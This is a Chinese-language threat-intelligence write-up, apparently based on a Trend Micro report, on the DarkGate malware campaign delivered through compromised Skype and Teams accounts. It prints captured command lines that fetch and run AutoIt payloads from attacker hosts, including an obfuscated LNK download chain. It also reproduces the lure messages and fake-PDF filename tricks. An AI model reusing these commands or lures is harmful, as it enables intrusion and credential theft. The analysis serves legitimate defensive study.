# [事件] DarkGate借被入侵Skype与Teams合作方账号发伪PDF排班VBS加载木马

* **攻击类型**：高危权限诱导（失陷合作伙伴即时通讯账号劫持、长空格伪装 PDF 扩展名诱骗与合法自动化工具加载远控木马）
* **活跃时间与地区**：2023 年 7 月至 9 月集中活跃（Trend Micro 2023 年 11 月 24 日发布日文专题披露）；攻击检测地域分布以美洲圈居首（41%），其次为亚洲、中东及非洲圈（31%）与欧洲圈（28%）
* **涉事软件与样本**：
  * **恶意家族**：`DarkGate`（趋势科技检出 `TrojanSpy.AutoIt.DARKGATE.AA`；2023 年 5 月起在俄语地下论坛 `eCrime` 广告宣传与出租；后阶段追加投放 `DarkGate` 或 `Remcos` 变种，并在遥测中关联 `Black Basta` 勒索软件工具集）
  * **被滥用通信与系统组件**：`Skype`（已失陷的外部供应链合作方账号）、`Microsoft Teams`（开放外部消息接收的企业环境）、`SharePoint`、`wscript.exe`、`cscript.exe`、`cmd.exe`、`curl.exe`、`AutoIt`（`Autoit3.exe` 与 `.au3` 脚本 `BzpXNT.au3`、`fIKXNA.au3`）
  * **恶意下载源与载荷文件名**：`hxxp://reactervnamnat[.]com:80`、`hxxp://reactervnamnat[.]com:80/msimqrqcjpz`、`hxxp://185.39.18[.]170/m/d2J`（投递 `hm3.vbs`）；追加载荷 `Folkevognsrugbrd.exe`、`logbackup_0.exe`、`sdvbs.exe`、`Vaabenstyringssystem.exe`、`Sdvaners.exe`、`Dropper.exe`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：盗用合作方账号潜入上下文对话与开放外部会话触达

* **行为序列与强迫交互**：
  1. **劫持可信供应链 Skype 账号并窃读聊天上下文**：攻击者据推测通过地下论坛流出凭据或此前针对关联母公司的入侵，获取受害企业外部供应商员工的 Skype 账号控制权；随即窃取两家组织间的既有对话线程内容，结合上下文语境构造极具可信度的文档名称。
  2. **利用 Teams 外部通信策略发起未受控私聊**：在未禁用外部用户消息的 Microsoft Teams 环境中，攻击者由组织外未知账号直接向目标员工投递恶意链接或附件，避开邮件网关安全检查。
* **真实诱骗原话 / 界面文案**：

> **【Skype 已失陷合作方窗口发送的诱骗原话（见图 3 实拍）】**
> * `"morning i send new documents agreements please check see and let me know for update"`（早安，我发送了新的协议文件，请查收查看并告知我更新情况）
>
> **【原文转述话术】**
> * 攻击者潜入受信任外部供应商与目标组织间的既有聊天线程，结合此前业务沟通语境，将恶意脚本命名为贴合双方合作内容的“新协议/组织变更文件”以催促受害者尽快查阅反馈。

![阶段 1 实景（报告原图）：2023年8-9月DarkGate攻击地区分布（美洲圈41%、亚太中东非洲31%、欧洲28%）](../../assets/report_screenshots/p1_perm/www-trendmicro-com-aacee9b543_c1be8adc.png)

![阶段 1 实景（报告原图）：Skype失陷供应商账号实景截图，附件显示NewAgreementsOpera...（悬停全名NewAgreementsOperationSystem.pdf          www.skype.vbs，54.5 KB）并配文催促查收](../../assets/report_screenshots/p1_perm/www-trendmicro-com-aacee9b543_4b606ced.png)

#### 阶段 2：长空白字符串隐藏 `.vbs` 扩展名与 SharePoint 压缩包伪 PDF 诱饵投递

* **行为序列与强迫交互**：
  1. **Skype 空白字符伪装 PDF 文档**：攻击者发送的 VBS 附件采用 `＜攻撃者が考案したファイル名.pdf> <空白文字列> www.skype[.]vbs` 命名格式（实景截图中为 `54.5 KB` 的 `NewAgreementsOperationSystem.pdf          www.skype.vbs`）。由于包含大量空格，聊天界面截断后仅展示前半段与 `.pdf`，诱导受害者误判其为常规 PDF 合作文档。
  2. **Teams 与 SharePoint 三重结构 LNK 诱饵**：在 Teams 路径中攻击者将 `.LNK` 文件伪装为 PDF；在更为复杂的三重分发结构中，攻击者诱导受害者访问其自建 SharePoint 站点，下载名为 `Significant company changes September.zip` 的压缩包，内含 5 个以公司架构调整与员工受影响清单为诱饵的 `.pdf.lnk` 快捷方式：
     * `Company_Transformations.pdf.lnk`
     * `Revamped_Organizational_Structure.pdf.lnk`
     * `Position_Guidelines.pdf.lnk`
     * `Fresh_Mission_and_Core_Values.pdf.lnk`
     * `Employees_Affected_by_Transition.pdf.lnk`
* **真实诱骗原话 / 界面文案**：

> **【伪装 PDF 文件名与 SharePoint 组织变革主题诱饵文案】**
> * `NewAgreementsOperationSystem.pdf          www.skype.vbs`
> * `Significant company changes September.zip`
> * `Company_Transformations.pdf.lnk` / `Revamped_Organizational_Structure.pdf.lnk` / `Position_Guidelines.pdf.lnk` / `Fresh_Mission_and_Core_Values.pdf.lnk` / `Employees_Affected_by_Transition.pdf.lnk`

#### 阶段 3：双击触发 `wscript.exe` / `LNK` 条件链、`curl` 改名自举与 `AutoIt` 进程注入

* **行为序列与强迫交互**：
  1. **VBS 脚本复制重命名 `curl.exe` 下载 AutoIt**：受害者基于对熟人供应商的信任下载并双击 VBS 文件后，`wscript.exe` 启动脚本并通过 `cmd.exe` 新建随机字符文件夹（如 `c:\zohn`），将系统目录 `C:\windows\system32\curl.exe` 复制并重命名为同名可执行文件（如 `zohn.exe`），随后向远程服务器请求合法的 `Autoit3.exe` 与恶意编译的 `.au3` 脚本（`BzpXNT.au3` / `fIKXNA.au3`）并执行。
  2. **LNK 条件回退链拉取 `hm3.vbs`**：若通过 SharePoint 压缩包双击 `.pdf.lnk`，快捷方式利用 `||` 条件执行语法在前置无效命令 `hm3` 失败后调用混淆后的 `cURl` 下载 `hm3.vbs` 至 `C:\Users\<USER>\AppData\Local\Temp\hm3.vbs`，再经 `cscript` 执行并同样复制 `curl.exe` 拉取 `Autoit3.exe` 与 DarkGate 脚本。
  3. **环境校验、合法进程注入与启动项持久化**：`.au3` 脚本首先核验 `%Program Files%` 存在且当前扫描用户名不为 `SYSTEM`（否则报错终止），随后解密载荷并在 `C:\Program Files (x86)` 下启动合法宿主进程（`iexplore.exe`、`GoogleUpdateBroker.exe`、`Dell.D3.WinSvc.UILauncher.exe`）实施内存注入；同时向 `C:\Users\<用户>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\<随机名>.lnk` 写入快捷方式实现开机自启，并在 `%ProgramData%` 下创建 7 位随机字符目录保存加密日志与配置。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的额外话术（仅在无法读取 `.au3` 文件时弹出报错消息框并中止执行）。

![阶段 3 实景（报告原图）：Trend Micro绘制的Skype投递VBS、复制curl.exe下载AutoIt3.exe与.au3文件并向宿主进程注入Shellcode完整感染链](../../assets/report_screenshots/p1_perm/www-trendmicro-com-aacee9b543_243332e4.png)

#### 阶段 4：隐蔽远控接管、数据窃取与多类后续载荷投放

* **行为序列与强迫交互**：
  1. **激活 DarkGate 核心远控与窃密模块**：内存驻留后，DarkGate 可执行目录遍历等侦察命令、自我更新与管理、部署远控工具（`RDP`、`hVNC`、`AnyDesk`）、启停加密货币挖矿、记录键盘击键、窃取浏览器数据并尝试权限提升。
  2. **伪装系统目录投放二阶段木马**：安装完成后，DarkGate 向 `C:/Intel/` 与 `%appdata%/Adobe/` 等目录投放伪装命名的后续载荷（经检测为 `DarkGate` 或 `Remcos` 变种），包括 `Folkevognsrugbrd.exe`、`logbackup_0.exe`、`sdvbs.exe`、`Vaabenstyringssystem.exe`、`Sdvaners.exe` 与 `Dropper.exe`；趋势科技遥测亦观测到 DarkGate 触发后引出与 `Black Basta` 勒索团伙关联的工具集。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段话术（全程为后台静默控制与载荷投递）。

---

### 真实样本静态逆向与代码对抗特征

* **VBS 阶段调用 `cmd.exe` 复制 `curl.exe` 并拉取 `AutoIt3.exe` 与 `.au3` 命令（Vision One RCA 捕获）**：
  ```cmd
  "C:\Windows\System32\cmd.exe" /c mkdir c:\zohn & cd /d c:\zohn & copy C:\windows\system32\curl.exe zohn.exe & zohn -o Autoit3.exe hxxp://reactervnamnat[.]com:80 & zohn -o BzpXNT.au3 hxxp://reactervnamnat[.]com:80/msimqrqcjpz & Autoit3.exe BzpXNT.au3
  ```
* **SharePoint 压缩包内 `.LNK` 文件的双引号拆分混淆与条件执行链**：
  ```cmd
  "C:\Windows\System32\cmd.exe" /c hm3 || EChO hm3 & PIN"G" hm3 || cURl h"t"t"p":"//"1"85.39".1"8".17"0"/m"/d"2"J" -o C:\Users\<USER>\AppData\Local\Temp\hm3.vbs & PIN"G" -n 4 hm3 || c"sCR"i"Pt" C:\Users\<USER>\AppData\Local\Temp\hm3.vbs & e"XI"t 'HlnLEG=OcCQmmcm
  ```
* **`.au3` 环境校验与宿主代理注入目标**：
  * 前置环境检查：校验 `%Program Files%` 目录存在，且当前用户名非 `SYSTEM`；校验通过后查找并解密 `.au3` 载荷，读取失败则弹窗报错退出。
  * 注入代理进程（位于 `C:\Program Files (x86)\`）：`iexplore.exe`、`GoogleUpdateBroker.exe`、`Dell.D3.WinSvc.UILauncher.exe`。
* **本地持久化与加密数据存储路径**：
  * 自启动快捷方式：`C:\Users\<用户>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\<随机名>.lnk`
  * 加密键盘记录与配置：`%ProgramData%\{7位随机字符}\{7位随机字符}\{日期}.log` 及同目录下 7 位随机字符加密配置文件（可由 Telekom Security 开源工具提取配置）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Trend Micro: DarkGate Distributed via Compromised Skype & Teams](https://www.trendmicro.com/ja_jp/research/23/k/darkgate-opens-organizations-for-attack-via-skype-teams.html)
